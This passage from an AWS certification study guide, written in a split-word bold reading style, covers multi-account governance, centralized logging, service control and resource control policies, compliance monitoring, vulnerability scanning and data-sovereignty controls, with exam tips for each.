**Migration strategy (what the "best answer" usually contains)**
1. **Inventory** <b>whe</b>re <b>y</b>ou <b>u</b>se RSA/ECC <b>a</b>nd <b>h</b>ow <b>lo</b>ng <b>t</b>he <b>prote</b>cted <b>da</b>ta <b>mu</b>st <b>st</b>ay <b>sec</b>ret.
2. **Prioritize** <b>lo</b>ng-<b>liv</b>ed <b>sensi</b>tive <b>da</b>ta <b>a</b>nd <b>traf</b>fic <b>ov</b>er <b>untru</b>sted <b>netw</b>orks.
3. <b>Ena</b>ble **hybrid** PQ TLS <b>fir</b>st, <b>sin</b>ce <b>i</b>t's <b>sa</b>fe <b>beca</b>use <b>t</b>he <b>class</b>ical <b>algor</b>ithm <b>i</b>s <b>sti</b>ll <b>the</b>re.
4. <b>Bui</b>ld **crypto-agility**: <b>abst</b>ract <b>t</b>he <b>algor</b>ithm <b>cho</b>ice <b>s</b>o <b>ke</b>ys, <b>certif</b>icates <b>a</b>nd <b>algor</b>ithms <b>c</b>an <b>b</b>e <b>swap</b>ped <b>eas</b>ily.
5. <b>U</b>se ML-DSA <b>f</b>or <b>n</b>ew <b>sign</b>ing <b>nee</b>ds <b>whe</b>re <b>verif</b>iers <b>supp</b>ort <b>i</b>t. **Test performance**, <b>beca</b>use <b>ke</b>ys <b>a</b>nd <b>signa</b>tures <b>a</b>re <b>lar</b>ger.

**Exam traps**
- "<b>Prot</b>ect <b>da</b>ta <b>i</b>n <b>tran</b>sit <b>agai</b>nst <b>fut</b>ure <b>quan</b>tum <b>decry</b>ption" → **hybrid post-quantum TLS (ML-KEM)** <b>o</b>n <b>endpo</b>ints <b>a</b>nd SDKs.
- "<b>Si</b>gn <b>firm</b>ware <b>wi</b>th <b>quan</b>tum-<b>resis</b>tant <b>signa</b>tures <b>mana</b>ged <b>b</b>y AWS" → **KMS ML-DSA keys**.
- ML-**KEM** = **K**<b>e</b>y <b>exch</b>ange. ML-**DSA** = **D**<b>igi</b>tal **S**<b>ignat</b>ures.

---
## Task 2.3: Multi-account governance

### Why many accounts, and how to organize them (skill 2.3.1) `[also: SCS]`

**Why not one big account?** <b>A</b>n AWS <b>acco</b>unt <b>i</b>s <b>t</b>he **strongest isolation boundary**: <b>sepa</b>rate <b>permis</b>sions, <b>quo</b>tas, <b>bil</b>ls <b>a</b>nd <b>bla</b>st <b>rad</b>ius. <b>A</b> <b>mist</b>ake <b>o</b>r <b>bre</b>ach <b>i</b>n <b>t</b>he <b>d</b>ev <b>acco</b>unt <b>c</b>an't <b>tou</b>ch <b>produ</b>ction. <b>S</b>o <b>compa</b>nies <b>u</b>se **many accounts**: <b>p</b>er <b>te</b>am, <b>p</b>er <b>enviro</b>nment, <b>p</b>er <b>work</b>load.

**AWS Organizations** <b>gro</b>ups <b>tho</b>se <b>acco</b>unts:
- <b>O</b>ne **management account** (<b>pa</b>ys <b>t</b>he <b>bi</b>ll <b>a</b>nd <b>crea</b>tes <b>acco</b>unts). <b>Ke</b>ep <b>i</b>t **almost empty**, <b>beca</b>use SCPs **don't apply to it**, <b>s</b>o <b>i</b>t's <b>t</b>he <b>mo</b>st <b>dange</b>rous <b>acco</b>unt.
- **Organizational Units (OUs)**: <b>fold</b>ers <b>o</b>f <b>acco</b>unts. <b>Poli</b>cies <b>atta</b>ched <b>t</b>o <b>a</b>n OU <b>app</b>ly <b>t</b>o <b>eve</b>ry <b>acco</b>unt <b>ins</b>ide.
- **Consolidated billing**: <b>o</b>ne <b>bi</b>ll, <b>comb</b>ined <b>vol</b>ume <b>disco</b>unts, <b>a</b>nd <b>sha</b>red <b>Savi</b>ngs <b>Pla</b>ns <b>a</b>nd <b>Rese</b>rved <b>Insta</b>nces.
- **Delegated administrator**: <b>r</b>un <b>secu</b>rity <b>serv</b>ices (GuardDuty, <b>Secu</b>rity <b>H</b>ub, <b>Con</b>fig <b>a</b>nd <b>oth</b>ers) <b>fr</b>om <b>a</b> <b>mem</b>ber <b>acco</b>unt <b>inst</b>ead <b>o</b>f <b>t</b>he <b>manag</b>ement <b>acco</b>unt.

**Recommended OU structure**
- **Security OU**: <b>a</b> **Log Archive** <b>acco</b>unt (<b>a</b>ll <b>lo</b>gs, <b>immut</b>able) <b>a</b>nd <b>a</b> **Security Tooling / Audit** <b>acco</b>unt (GuardDuty, <b>Secu</b>rity <b>H</b>ub <b>adm</b>in).
- **Infrastructure OU**: <b>netw</b>ork <b>acco</b>unt (<b>Tran</b>sit <b>Gate</b>way, <b>egr</b>ess, DNS), <b>sha</b>red <b>serv</b>ices.
- **Workloads OU**: <b>spl</b>it <b>in</b>to **Prod** <b>a</b>nd **Non-Prod**.
- **Sandbox OU**: <b>experi</b>ments, <b>wi</b>th <b>tig</b>ht <b>budg</b>ets.
- **Policy Staging OU**: <b>te</b>st <b>n</b>ew SCPs <b>bef</b>ore <b>appl</b>ying <b>th</b>em <b>wid</b>ely.
- **Suspended OU**: <b>clo</b>sed <b>o</b>r <b>quaran</b>tined <b>acco</b>unts, <b>wi</b>th <b>de</b>ny-<b>a</b>ll <b>poli</b>cies.

**AWS Control Tower** <b>se</b>ts <b>a</b>ll <b>o</b>f <b>th</b>is <b>u</b>p <b>a</b>nd <b>kee</b>ps <b>i</b>t <b>gove</b>rned. <b>T</b>he <b>res</b>ult <b>i</b>s <b>cal</b>led <b>a</b> **landing zone**: <b>a</b> <b>p</b>re-<b>confi</b>gured <b>mul</b>ti-<b>acco</b>unt <b>enviro</b>nment <b>wi</b>th <b>secu</b>rity <b>basel</b>ines.
- <b>Crea</b>tes <b>t</b>he <b>Secu</b>rity OU, <b>L</b>og <b>Arch</b>ive <b>a</b>nd <b>Aud</b>it <b>acco</b>unts, <b>a</b>n <b>o</b>rg-<b>wi</b>de CloudTrail, <b>Con</b>fig <b>a</b>nd IAM <b>Iden</b>tity <b>Cen</b>ter.
- **Controls** (<b>form</b>erly <b>guard</b>rails), <b>i</b>n <b>thr</b>ee <b>kin</b>ds:
  - **Preventive**: SCPs/RCPs <b>th</b>at <b>blo</b>ck <b>acti</b>ons (<b>f</b>or <b>exam</b>ple "<b>disa</b>llow <b>dele</b>ting CloudTrail").
  - **Detective**: AWS <b>Con</b>fig <b>rul</b>es <b>th</b>at <b>det</b>ect <b>a</b>nd <b>rep</b>ort <b>viola</b>tions.
  - **Proactive**: CloudFormation <b>hoo</b>ks <b>th</b>at <b>che</b>ck <b>resou</b>rces **before** <b>th</b>ey're <b>crea</b>ted.
- **Region deny**: <b>blo</b>ck <b>a</b>ll <b>Regi</b>ons <b>exc</b>ept <b>appr</b>oved <b>on</b>es.
- **Drift detection**: <b>ale</b>rts <b>wh</b>en <b>some</b>one <b>chan</b>ges <b>t</b>he <b>land</b>ing <b>zo</b>ne <b>outs</b>ide <b>Cont</b>rol <b>Tow</b>er.
- **Account Factory**: <b>se</b>lf-<b>serv</b>ice <b>crea</b>tion <b>o</b>f <b>n</b>ew, <b>compl</b>iant <b>acco</b>unts (<b>thro</b>ugh <b>Serv</b>ice <b>Cata</b>log). <b>Custo</b>mize <b>th</b>em <b>wi</b>th **Account Factory Customization (AFC)** <b>bluep</b>rints (CloudFormation/<b>Terra</b>form <b>templ</b>ates <b>appl</b>ied <b>a</b>t <b>crea</b>tion), **Account Factory for Terraform (AFT)** (<b>a</b> GitOps <b>pipe</b>line <b>th</b>at <b>crea</b>tes <b>acco</b>unts <b>fr</b>om <b>Terra</b>form <b>co</b>de), <b>o</b>r **Customizations for Control Tower (CfCT)** (CloudFormation/SCPs <b>appl</b>ied <b>automat</b>ically <b>t</b>o OUs).
- <b>Y</b>ou <b>c</b>an **enroll existing accounts** <b>in</b>to <b>Cont</b>rol <b>Tow</b>er.

**Exam traps**
- "<b>Se</b>lf-<b>serv</b>ice, <b>compl</b>iant <b>acco</b>unt <b>provis</b>ioning <b>wi</b>th <b>base</b>line <b>netwo</b>rking <b>a</b>nd <b>secu</b>rity" → **Control Tower Account Factory** (+ AFC/AFT <b>customi</b>zations).
- "<b>S</b>et <b>u</b>p <b>a</b> <b>gove</b>rned <b>mul</b>ti-<b>acco</b>unt <b>enviro</b>nment <b>quic</b>kly <b>wi</b>th <b>be</b>st <b>pract</b>ices" → **Control Tower landing zone**.

### Centralized logging, including AI usage (skill 2.3.2) `[also: SCS]`

<b>T</b>he <b>go</b>al: <b>eve</b>ry <b>acco</b>unt's <b>secu</b>rity-<b>rele</b>vant <b>lo</b>gs <b>fl</b>ow <b>in</b>to <b>t</b>he **Log Archive** <b>acco</b>unt, <b>whe</b>re <b>nob</b>ody (<b>n</b>ot <b>ev</b>en <b>acco</b>unt <b>adm</b>ins) <b>c</b>an <b>tam</b>per <b>wi</b>th <b>th</b>em, <b>a</b>nd <b>t</b>he <b>secu</b>rity <b>te</b>am <b>c</b>an <b>anal</b>yze <b>th</b>em <b>i</b>n <b>o</b>ne <b>pla</b>ce.

- **AWS CloudTrail** <b>reco</b>rds **every API call** (<b>w</b>ho, <b>wh</b>at, <b>wh</b>en, <b>fr</b>om <b>whe</b>re).
  - <b>A</b>n **organization trail**, <b>crea</b>ted <b>on</b>ce <b>i</b>n <b>t</b>he <b>manag</b>ement <b>acco</b>unt, <b>cov</b>ers <b>eve</b>ry <b>acco</b>unt <b>a</b>nd <b>Reg</b>ion <b>automat</b>ically <b>a</b>nd <b>deli</b>vers <b>t</b>o <b>a</b>n S3 <b>buc</b>ket <b>i</b>n <b>L</b>og <b>Arch</b>ive.
  - <b>Prot</b>ect <b>t</b>he <b>lo</b>gs <b>wi</b>th **S3 Object Lock** (WORM, <b>wri</b>te <b>on</b>ce <b>re</b>ad <b>ma</b>ny: <b>c</b>an't <b>b</b>e <b>dele</b>ted <b>unt</b>il <b>t</b>he <b>reten</b>tion <b>da</b>te), KMS <b>encry</b>ption <b>a</b>nd **log file integrity validation** (<b>dig</b>est <b>fil</b>es <b>pro</b>ve <b>noth</b>ing <b>w</b>as <b>alte</b>red).
  - *<b>Manag</b>ement <b>eve</b>nts* (<b>cre</b>ate/<b>del</b>ete <b>resou</b>rces) <b>a</b>re <b>log</b>ged <b>b</b>y <b>defa</b>ult. **Data events** (S3 <b>obj</b>ect <b>rea</b>ds, <b>Lam</b>bda <b>invoca</b>tions, DynamoDB <b>it</b>em <b>opera</b>tions) <b>mu</b>st <b>b</b>e <b>enab</b>led <b>a</b>nd <b>co</b>st <b>ext</b>ra.
  - **CloudTrail Lake**: <b>a</b> <b>mana</b>ged <b>sto</b>re <b>y</b>ou <b>que</b>ry <b>wi</b>th **SQL**, <b>wi</b>th <b>lo</b>ng <b>reten</b>tion (<b>u</b>p <b>t</b>o 10 <b>yea</b>rs) <b>a</b>nd <b>immut</b>able <b>eve</b>nt <b>da</b>ta <b>sto</b>res.
- **AWS Config** <b>reco</b>rds **resource configurations over time** ("<b>wh</b>at <b>d</b>id <b>th</b>is <b>secu</b>rity <b>gro</b>up <b>lo</b>ok <b>li</b>ke <b>la</b>st <b>Tues</b>day?"). <b>Tu</b>rn <b>o</b>n <b>recor</b>ders <b>i</b>n <b>eve</b>ry <b>acco</b>unt <b>a</b>nd <b>Reg</b>ion, <b>a</b>nd <b>u</b>se <b>a</b>n **aggregator** <b>i</b>n <b>t</b>he <b>secu</b>rity <b>acco</b>unt <b>f</b>or <b>o</b>ne <b>o</b>rg-<b>wi</b>de <b>vi</b>ew.
- **Amazon GuardDuty**: <b>thr</b>eat <b>detec</b>tion <b>th</b>at <b>anal</b>yzes CloudTrail, VPC <b>Fl</b>ow <b>Lo</b>gs, DNS <b>lo</b>gs <b>a</b>nd <b>mo</b>re (<b>compro</b>mised <b>insta</b>nces, <b>cry</b>pto-<b>min</b>ing, <b>crede</b>ntial <b>mis</b>use).
- **AWS Security Hub**: <b>cent</b>ral <b>dashb</b>oard <b>o</b>f <b>find</b>ings <b>a</b>nd <b>compl</b>iance <b>che</b>cks. <b>U</b>se <b>a</b> <b>deleg</b>ated <b>adm</b>in, **cross-Region aggregation** <b>a</b>nd **central configuration**.
- **Amazon Security Lake**: <b>coll</b>ects <b>secu</b>rity <b>lo</b>gs <b>fr</b>om AWS <b>a</b>nd <b>thi</b>rd <b>part</b>ies <b>in</b>to <b>a</b>n S3 <b>da</b>ta <b>la</b>ke <b>i</b>n <b>t</b>he <b>stan</b>dard **OCSF** <b>sch</b>ema (<b>Op</b>en <b>Cyberse</b>curity <b>Sch</b>ema <b>Frame</b>work), <b>s</b>o SIEM <b>too</b>ls <b>c</b>an <b>subsc</b>ribe.
- **CloudWatch Logs** <b>central</b>ization: <b>cro</b>ss-<b>acco</b>unt <b>subscri</b>ptions <b>a</b>nd <b>cro</b>ss-<b>acco</b>unt <b>observa</b>bility.

**AI model invocation logging**
- CloudTrail <b>reco</b>rds **that** `InvokeModel` <b>w</b>as <b>cal</b>led, **but not the prompt or response**.
- <b>T</b>o <b>capt</b>ure **content**, <b>tu</b>rn <b>o</b>n **Bedrock model invocation logging** (<b>i</b>t's **off by default**) <b>i</b>n <b>ea</b>ch <b>acco</b>unt. <b>I</b>t <b>wri</b>tes <b>prom</b>pts, <b>respo</b>nses <b>a</b>nd <b>meta</b>data <b>t</b>o **CloudWatch Logs and/or S3**.
- <b>Centr</b>alize <b>in</b>to <b>t</b>he <b>L</b>og <b>Arch</b>ive (S3 <b>replic</b>ation <b>o</b>r <b>cro</b>ss-<b>acco</b>unt <b>deli</b>very), <b>encr</b>ypt <b>wi</b>th KMS, <b>a</b>nd <b>u</b>se **CloudWatch Logs data protection policies** <b>t</b>o **mask PII** <b>automat</b>ically. <b>S</b>et <b>reten</b>tion.
- <b>F</b>or <b>age</b>nts: CloudTrail <b>capt</b>ures AgentCore API <b>cal</b>ls, <b>a</b>nd **AgentCore Observability** <b>prov</b>ides <b>tra</b>ces.

**Exam traps**
- "<b>Audi</b>tors <b>ne</b>ed <b>a</b>ll <b>prom</b>pts <b>a</b>nd <b>respo</b>nses <b>o</b>f GenAI <b>ap</b>ps <b>acr</b>oss <b>acco</b>unts, <b>wi</b>th PII <b>mas</b>ked" → **Bedrock invocation logging → central logs + CloudWatch Logs data protection**.
- "<b>Lo</b>gs <b>mu</b>st <b>b</b>e <b>tam</b>per-<b>pro</b>of" → **Object Lock + integrity validation** <b>i</b>n <b>a</b> <b>dedic</b>ated <b>L</b>og <b>Arch</b>ive <b>acco</b>unt.
- "SQL <b>quer</b>ies <b>ov</b>er <b>yea</b>rs <b>o</b>f API <b>acti</b>vity" → **CloudTrail Lake**.

### Sharing resources across accounts (skill 2.3.3) `[also: ANS]`

**AWS RAM (Resource Access Manager)** <b>sha</b>res <b>a</b> <b>reso</b>urce <b>own</b>ed <b>b</b>y <b>o</b>ne <b>acco</b>unt <b>wi</b>th <b>oth</b>er <b>acco</b>unts, OUs <b>o</b>r <b>t</b>he <b>who</b>le <b>o</b>rg, **without copying it**. <b>Comm</b>only <b>sha</b>red:
- **Transit Gateways**, **VPC subnets** (VPC <b>shar</b>ing), **Route 53 Resolver rules**, **prefix lists**, **IPAM pools**, **Network Firewall policies**, **VPC Lattice service networks**.
- **Private CAs**, <b>Lice</b>nse <b>Mana</b>ger <b>configu</b>rations, <b>Capa</b>city <b>Reserv</b>ations, <b>Gl</b>ue <b>Da</b>ta <b>Cata</b>logs, <b>Aur</b>ora <b>clus</b>ters (<b>f</b>or <b>clon</b>ing), <b>a</b>nd <b>mo</b>re.
- <b>Y</b>ou <b>c</b>an <b>rest</b>rict <b>shar</b>ing <b>t</b>o **within the org only**, <b>a</b>nd **customer managed permissions** <b>nar</b>row <b>wh</b>at <b>t</b>he <b>recip</b>ients <b>c</b>an <b>d</b>o.

**Typical pattern**: <b>a</b> <b>cent</b>ral **network account** <b>ow</b>ns <b>t</b>he <b>Tran</b>sit <b>Gate</b>way <b>a</b>nd <b>sha</b>res <b>i</b>t <b>v</b>ia RAM. <b>Work</b>load <b>acco</b>unts <b>cre</b>ate TGW <b>attach</b>ments <b>f</b>or <b>the</b>ir VPCs (<b>au</b>to-<b>acce</b>pted <b>wit</b>hin <b>t</b>he <b>o</b>rg), <b>a</b>nd <b>t</b>he <b>netw</b>ork <b>te</b>am <b>cont</b>rols <b>t</b>he TGW <b>rou</b>te <b>tab</b>les.

**Exam trap:** "<b>Netw</b>ork <b>te</b>am <b>ow</b>ns <b>t</b>he <b>Tran</b>sit <b>Gate</b>way; <b>work</b>load <b>acco</b>unts <b>att</b>ach <b>the</b>ir <b>o</b>wn VPCs" → **share the TGW via RAM**.

### SCPs, RCPs and declarative policies (skill 2.3.4) `[also: SCS]`

**SCPs (Service Control Policies)**: <b>a</b> <b>ceil</b>ing <b>o</b>n <b>wh</b>at **IAM users and roles in member accounts** <b>c</b>an <b>d</b>o, <b>ro</b>ot <b>us</b>er <b>incl</b>uded.
- <b>Typi</b>cal <b>us</b>es: **Region deny**; <b>prot</b>ect <b>secu</b>rity <b>serv</b>ices ("<b>de</b>ny `cloudtrail:StopLogging`, `guardduty:DeleteDetector`"); **deny leaving the organization**; <b>de</b>ny <b>ro</b>ot <b>us</b>er <b>acti</b>ons; <b>requ</b>ire **IMDSv2** (<b>t</b>he <b>sec</b>ure <b>inst</b>ance <b>meta</b>data <b>serv</b>ice), <b>encry</b>ption <b>o</b>r <b>ta</b>gs; <b>rest</b>rict <b>inst</b>ance <b>typ</b>es; <b>rest</b>rict **Bedrock models**.
- **Do not affect** <b>t</b>he <b>manag</b>ement <b>acco</b>unt, <b>a</b>nd <b>d</b>on't <b>rest</b>rict **service-linked roles**.
- <b>Reg</b>ion <b>de</b>ny <b>nee</b>ds <b>ca</b>re: **global services** (IAM, CloudFront, <b>Rou</b>te 53, <b>Organiz</b>ations, <b>Supp</b>ort) <b>r</b>un <b>fr</b>om `us-east-1`. <b>T</b>he SCP <b>us</b>es **`NotAction`** <b>t</b>o <b>exe</b>mpt <b>th</b>em:

```json
{
  "Effect": "Deny",
  "NotAction": ["iam:*", "organizations:*", "route53:*", "cloudfront:*", "support:*", "sts:*"],
  "Resource": "*",
  "Condition": {"StringNotEquals": {"aws:RequestedRegion": ["eu-central-1", "eu-west-1"]}}
}
```

**RCPs (Resource Control Policies)**: <b>a</b> <b>ceil</b>ing <b>o</b>n <b>wh</b>at <b>c</b>an <b>b</b>e <b>do</b>ne **to resources** <b>i</b>n <b>mem</b>ber <b>acco</b>unts, **by anyone**, <b>inclu</b>ding <b>princ</b>ipals <b>outs</b>ide <b>t</b>he <b>o</b>rg. <b>Suppo</b>rted <b>f</b>or S3, STS, KMS, SQS <b>a</b>nd <b>Secr</b>ets <b>Mana</b>ger (<b>a</b>nd <b>grow</b>ing). <b>Typi</b>cal <b>us</b>es: **only principals in my org may access my S3/KMS/Secrets**, <b>enfo</b>rce TLS, <b>blo</b>ck <b>exte</b>rnal <b>ro</b>le <b>assum</b>ption, <b>requ</b>ire <b>encry</b>ption.

**Declarative policies**: <b>s</b>et <b>a</b> **configuration baseline** <b>f</b>or EC2/VPC <b>acr</b>oss <b>t</b>he <b>o</b>rg, <b>a</b>nd <b>i</b>t <b>sta</b>ys <b>enfo</b>rced <b>ev</b>en <b>a</b>s <b>n</b>ew <b>feat</b>ures <b>lau</b>nch. <b>F</b>or <b>exam</b>ple: **block public sharing of AMIs and EBS snapshots**, <b>defa</b>ult <b>t</b>o **IMDSv2**, <b>tu</b>rn <b>o</b>n **VPC Block Public Access**. <b>Unl</b>ike SCPs (<b>whi</b>ch <b>blo</b>ck API <b>cal</b>ls), <b>declar</b>ative <b>poli</b>cies <b>s</b>et <b>t</b>he <b>serv</b>ice's <b>o</b>wn <b>configu</b>ration.

**Exam traps**
- "<b>De</b>ny <b>u</b>se <b>o</b>f <b>n</b>on-EU <b>Regi</b>ons <b>exc</b>ept <b>glo</b>bal <b>serv</b>ices" → **SCP with `aws:RequestedRegion` + `NotAction` exemptions**.
- "<b>Ens</b>ure <b>o</b>ur S3 <b>da</b>ta <b>c</b>an't <b>b</b>e <b>acce</b>ssed <b>b</b>y <b>exte</b>rnal <b>princ</b>ipals <b>o</b>rg-<b>wi</b>de" → **RCP**.
- "<b>Blo</b>ck <b>pub</b>lic AMIs <b>a</b>nd <b>snaps</b>hots <b>o</b>rg-<b>wi</b>de" → **declarative policy**.
- "SCP <b>doe</b>sn't <b>st</b>op <b>t</b>he <b>manag</b>ement <b>acco</b>unt" → <b>corr</b>ect, <b>i</b>t <b>c</b>an't.

### Automated compliance monitoring (skill 2.3.5) `[also: SCS, SOA]`

**AWS Config rules** <b>eval</b>uate <b>whet</b>her <b>resou</b>rces <b>com</b>ply ("<b>a</b>re <b>a</b>ll EBS <b>volu</b>mes <b>encry</b>pted?", "<b>i</b>s SSH <b>op</b>en <b>t</b>o 0.0.0.0/0?").
- **Managed rules** (<b>hund</b>reds <b>rea</b>dy-<b>ma</b>de), **custom rules** (<b>Lam</b>bda, <b>o</b>r **Guard**, <b>a</b> <b>pol</b>icy-<b>a</b>s-<b>co</b>de <b>lang</b>uage), <b>a</b>nd **proactive mode** (<b>eval</b>uate <b>bef</b>ore <b>crea</b>tion).
- **Conformance packs**: <b>bund</b>les <b>o</b>f <b>rul</b>es (<b>f</b>or <b>exam</b>ple <b>a</b> CIS <b>pa</b>ck) <b>depl</b>oyed **org-wide**.
- **Auto-remediation**: <b>att</b>ach <b>a</b>n **SSM Automation** <b>runb</b>ook <b>th</b>at <b>fix</b>es <b>t</b>he <b>viola</b>tion (<b>encr</b>ypt, <b>clo</b>se <b>t</b>he <b>po</b>rt).
- **Aggregators** <b>gi</b>ve <b>o</b>ne <b>vi</b>ew <b>acr</b>oss <b>acco</b>unts.

**AWS Security Hub CSPM** (<b>Clo</b>ud <b>Secu</b>rity <b>Post</b>ure <b>Manag</b>ement):
- <b>Ru</b>ns **security standards** <b>contin</b>uously: **AWS Foundational Security Best Practices (FSBP)**, **CIS** AWS <b>Founda</b>tions <b>Bench</b>mark, **PCI DSS**, **NIST 800-53**. <b>I</b>t <b>us</b>es <b>Con</b>fig <b>und</b>er <b>t</b>he <b>ho</b>od.
- <b>Giv</b>es <b>a</b> **security score**, **automation rules** (<b>au</b>to-<b>supp</b>ress <b>o</b>r <b>esca</b>late <b>find</b>ings), <b>a</b>nd <b>aggreg</b>ation <b>acr</b>oss <b>acco</b>unts <b>a</b>nd <b>Regi</b>ons.
- <b>Coll</b>ects <b>find</b>ings <b>fr</b>om GuardDuty, <b>Inspe</b>ctor, <b>Mac</b>ie <b>a</b>nd <b>Acc</b>ess <b>Anal</b>yzer. **Central configuration** <b>poli</b>cies <b>ena</b>ble <b>stand</b>ards <b>i</b>n <b>a</b>ll <b>acco</b>unts.

**Exam traps**
- "<b>Conti</b>nuous CIS <b>compl</b>iance <b>acr</b>oss <b>a</b>ll <b>acco</b>unts <b>wi</b>th <b>dashb</b>oards" → **Security Hub CSPM with the CIS standard (delegated admin)**.
- "<b>Automat</b>ically <b>f</b>ix <b>n</b>on-<b>compl</b>iant <b>resou</b>rces" → **Config rule + SSM Automation remediation**.

### Vulnerability scanning and patching (skill 2.3.6) `[also: SCS, SOA]`

**Amazon Inspector**: <b>conti</b>nuous <b>vulnera</b>bility <b>scan</b>ning, <b>enab</b>led <b>o</b>rg-<b>wi</b>de <b>thro</b>ugh <b>a</b> <b>deleg</b>ated <b>adm</b>in:
- **EC2**: <b>wi</b>th <b>t</b>he SSM <b>age</b>nt, <b>o</b>r **agentless** (<b>sca</b>ns EBS <b>snaps</b>hots).
- **ECR images**: <b>conti</b>nuous, <b>r</b>e-<b>scan</b>ned <b>wh</b>en <b>n</b>ew CVEs <b>app</b>ear.
- **Lambda**: <b>depend</b>encies <b>a</b>nd <b>co</b>de.
- **CI/CD** <b>scan</b>ning, **network reachability** (<b>whi</b>ch <b>por</b>ts <b>a</b>re <b>actu</b>ally <b>reach</b>able <b>fr</b>om <b>t</b>he <b>inte</b>rnet), **SBOM** <b>exp</b>ort (<b>a</b> <b>soft</b>ware <b>bi</b>ll <b>o</b>f <b>mater</b>ials, <b>list</b>ing <b>eve</b>ry <b>pack</b>age), CIS <b>bench</b>mark <b>assess</b>ments.
- <b>Find</b>ings <b>a</b>re **risk-scored** <b>i</b>n <b>cont</b>ext (<b>a</b> CVE <b>o</b>n <b>a</b>n <b>inte</b>rnet-<b>reach</b>able <b>inst</b>ance <b>sco</b>res <b>hig</b>her).

**AWS Systems Manager Patch Manager**:
- **Patch baselines** <b>dec</b>ide <b>whi</b>ch <b>patc</b>hes <b>a</b>re <b>appr</b>oved (<b>f</b>or <b>exam</b>ple "<b>crit</b>ical <b>secu</b>rity <b>patc</b>hes 7 <b>da</b>ys <b>aft</b>er <b>rele</b>ase").
- **Patch policies** <b>v</b>ia **Quick Setup** <b>app</b>ly <b>patc</b>hing **across accounts and Regions** <b>fr</b>om <b>o</b>ne <b>pla</b>ce, <b>r</b>un <b>dur</b>ing **maintenance windows**, <b>a</b>nd <b>rep</b>ort **compliance**.

**Immutable alternative**: <b>d</b>on't <b>pat</b>ch <b>runn</b>ing <b>serv</b>ers. <b>Bui</b>ld <b>a</b> <b>n</b>ew <b>patc</b>hed **golden AMI** <b>wi</b>th **EC2 Image Builder** <b>pipel</b>ines, <b>th</b>en <b>ro</b>ll <b>i</b>t <b>o</b>ut <b>wi</b>th <b>a</b>n **Auto Scaling group instance refresh**.

**Exam traps**
- "<b>Pat</b>ch <b>a</b>ll EC2 <b>acr</b>oss 100 <b>acco</b>unts <b>wee</b>kly <b>a</b>nd <b>rep</b>ort <b>compl</b>iance" → **Patch Manager patch policies (Quick Setup)**.
- "<b>Contin</b>uously <b>fi</b>nd <b>vulnerab</b>ilities <b>i</b>n EC2, <b>conta</b>iners <b>a</b>nd <b>Lam</b>bda <b>o</b>rg-<b>wi</b>de" → **Inspector (delegated admin)**.

---

## Task 2.4: Compliance requirements

### Data protection requirements (skill 2.4.1) `[also: SCS]`

<b>A</b> <b>da</b>ta <b>prote</b>ction <b>requir</b>ement <b>i</b>n <b>a</b> <b>ques</b>tion <b>usua</b>lly <b>ma</b>ps <b>t</b>o <b>th</b>is <b>check</b>list:

| <b>Requir</b>ement | <b>Cont</b>rols |
|---|---|
| **Encrypt at rest** | KMS <b>cust</b>omer <b>mana</b>ged <b>ke</b>ys, CloudHSM, <b>defa</b>ult <b>encry</b>ption (EBS, S3) |
| **Encrypt in transit** | TLS/mTLS, MACsec <b>o</b>r IPsec <b>ov</b>er <b>Dir</b>ect <b>Conn</b>ect |
| **Restrict access** | <b>Lea</b>st <b>privi</b>lege, ABAC, <b>La</b>ke <b>Forma</b>tion <b>fi</b>ne-<b>grai</b>ned, **S3 Block Public Access**, <b>da</b>ta <b>perim</b>eter |
| **Audit who accessed what** | CloudTrail <b>da</b>ta <b>eve</b>nts, S3 <b>ser</b>ver <b>acc</b>ess <b>lo</b>gs, <b>data</b>base <b>aud</b>it <b>lo</b>gs, <b>Bedr</b>ock <b>invoc</b>ation <b>lo</b>gs |
| **Find sensitive data** | **Amazon Macie**, <b>whi</b>ch <b>sca</b>ns S3 <b>t</b>o <b>disc</b>over <b>a</b>nd <b>clas</b>sify PII <b>a</b>nd <b>creden</b>tials |
| **Mask sensitive data** | CloudWatch <b>Lo</b>gs / SNS <b>da</b>ta <b>prote</b>ction <b>poli</b>cies, <b>Bedr</b>ock <b>Guard</b>rails PII <b>filt</b>ers |
| **Immutable backups** | **AWS Backup Vault Lock**, **S3 Object Lock** |
| **Retention and deletion** | S3 <b>lifec</b>ycle, DynamoDB TTL, <b>Iceb</b>erg <b>dele</b>tes <b>f</b>or <b>t</b>he <b>rig</b>ht <b>t</b>o <b>eras</b>ure |

### Regulatory and sovereignty requirements (skill 2.4.2)

**Data sovereignty** <b>mea</b>ns <b>da</b>ta <b>i</b>s <b>subj</b>ect <b>t</b>o <b>t</b>he <b>la</b>ws <b>o</b>f <b>t</b>he <b>coun</b>try <b>whe</b>re <b>i</b>t's <b>sto</b>red <b>a</b>nd <b>proce</b>ssed, <b>a</b>nd <b>so</b>me <b>regula</b>tions <b>al</b>so <b>dem</b>and <b>th</b>at **foreign parties (including the cloud provider) can't access it**. <b>Cont</b>rols, <b>fr</b>om <b>simp</b>lest <b>t</b>o <b>stron</b>gest:

1. **Keep data in approved Regions**: <b>dep</b>loy <b>on</b>ly <b>the</b>re, <b>a</b>nd <b>enfo</b>rce <b>i</b>t <b>wi</b>th <b>a</b>n **SCP Region deny** <b>o</b>r **Control Tower Region deny**.
2. **Customer-controlled keys**: <b>cust</b>omer <b>mana</b>ged KMS <b>ke</b>ys <b>wi</b>th <b>restri</b>ctive <b>poli</b>cies. <b>F</b>or <b>stro</b>nger <b>guara</b>ntees, **CloudHSM** (<b>so</b>le <b>cont</b>rol) <b>o</b>r **External Key Store (XKS)** (<b>ke</b>ys <b>nev</b>er <b>sto</b>red <b>i</b>n AWS <b>a</b>t <b>a</b>ll; <b>y</b>ou <b>c</b>an <b>c</b>ut AWS <b>o</b>ff <b>fr</b>om <b>decry</b>pting).
3. **AWS Nitro System**: <b>t</b>he <b>hyper</b>visor <b>des</b>ign <b>ensu</b>res **no AWS operator can access** <b>cust</b>omer <b>workl</b>oads <b>o</b>r <b>mem</b>ory. <b>Ci</b>te <b>i</b>t <b>wh</b>en <b>ask</b>ed <b>abo</b>ut <b>prov</b>ider <b>acc</b>ess.
4. **Dedicated infrastructure** <b>whe</b>re <b>requ</b>ired: <b>Dedic</b>ated <b>Hos</b>ts, **Outposts** (<b>o</b>n <b>yo</b>ur <b>prem</b>ises), <b>Loc</b>al <b>Zon</b>es.
